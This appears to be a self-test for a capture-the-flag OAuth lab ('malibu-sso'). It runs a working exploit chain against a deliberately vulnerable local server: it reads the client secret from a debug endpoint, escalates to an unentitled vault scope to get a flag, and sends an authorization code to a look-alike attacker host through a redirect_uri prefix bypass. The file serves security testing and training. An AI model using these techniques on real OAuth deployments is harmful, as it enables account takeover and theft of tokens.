// Self-check for malibu-sso (M14) — OAuth redirect_uri bypass + over-broad scope.
import assert from "node:assert/strict";
import { createMalibuServer } from "../app/server.js";

const FLAG = "RP{malibu-sso_k1_selftest}";
const events = [];
const srv = createMalibuServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => (events.push({ event, evidence }), { ok: true, status: 200 }),
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const req = (p, o = {}) => fetch(base + p, { redirect: "manual", ...o });

try {
  assert.equal((await req("/health")).status, 200);

  // Sign in as the ordinary employee.
  const login = await req("/login", { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: "email=d.ward%40oceanbay.systems&password=malibu77" });
  assert.equal(login.status, 302);
  const cookie = login.headers.get("set-cookie").split(";")[0];

  // Recover client credentials (any employee can).
  const dbg = await (await req("/oauth/debug/client", { headers: { cookie } })).json();
  assert.equal(dbg.client_id, "casino-portal");
  const secret = dbg.client_secret;

  // --- k1: over-broad scope. Ask for casino:vault although an employee is not entitled. ---
  const authz = await req(`/oauth/authorize?response_type=code&client_id=casino-portal&redirect_uri=${encodeURIComponent("https://casino.malibu-club.vc/cb")}&scope=${encodeURIComponent("casino:vault")}&state=xyz`, { headers: { cookie } });
  assert.equal(authz.status, 302);
  const loc = new URL(authz.headers.get("location"));
  const code = loc.searchParams.get("code");
  assert.ok(code, "authorization code issued");
  assert.equal(loc.searchParams.get("state"), "xyz");

  const tok = await (await req("/oauth/token", { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: `grant_type=authorization_code&code=${code}&client_id=casino-portal&client_secret=${secret}&redirect_uri=${encodeURIComponent("https://casino.malibu-club.vc/cb")}` })).json();
  assert.ok(tok.access_token, "token issued");
  assert.equal(tok.scope, "casino:vault");

  // Without the scope, the vault is forbidden (control works for the right reason).
  const noScopeAuthz = await req(`/oauth/authorize?response_type=code&client_id=casino-portal&redirect_uri=${encodeURIComponent("https://casino.malibu-club.vc/cb")}&scope=profile`, { headers: { cookie } });
  const noScopeCode = new URL(noScopeAuthz.headers.get("location")).searchParams.get("code");
  const noScopeTok = await (await req("/oauth/token", { method: "POST", headers: { "content-type": "application/x-www-form-urlencoded" }, body: `grant_type=authorization_code&code=${noScopeCode}&client_id=casino-portal&client_secret=${secret}` })).json();
  const forbidden = await req("/api/casino/vault", { headers: { authorization: `Bearer ${noScopeTok.access_token}` } });
  assert.equal(forbidden.status, 403, "profile-scope token must not read the vault");

  // The escalated token reads the vault -> flag.
  const vault = await req("/api/casino/vault", { headers: { authorization: `Bearer ${tok.access_token}` } });
  assert.equal(vault.status, 200);
  const vj = await vault.json();
  assert.equal(vj.floor_key, FLAG, "vault returns the flag");
  assert.ok(vj.note.includes("whistler_"), "story artifact present");

  // --- k2: redirect_uri bypass. A look-alike host passes the startsWith check. ---
  assert.equal(events.length, 0, "no redirect impact yet");
  const evil = "https://casino.malibu-club.vc.evilcollector.test/cb";
  const bypass = await req(`/oauth/authorize?response_type=code&client_id=casino-portal&redirect_uri=${encodeURIComponent(evil)}&scope=profile`, { headers: { cookie } });
  assert.equal(bypass.status, 302);
  assert.ok(new URL(bypass.headers.get("location")).host.endsWith("evilcollector.test"), "code delivered to attacker host");
  assert.equal(events.length, 1);
  assert.equal(events[0].event, "impact.proven");
  assert.equal(events[0].evidence.action, "oauth_redirect_uri_bypass");

  console.log("[malibu-sso] self-test OK — over-broad scope reads the vault; redirect_uri startsWith bypass delivers a code to an attacker host.");
} finally {
  srv.close();
}
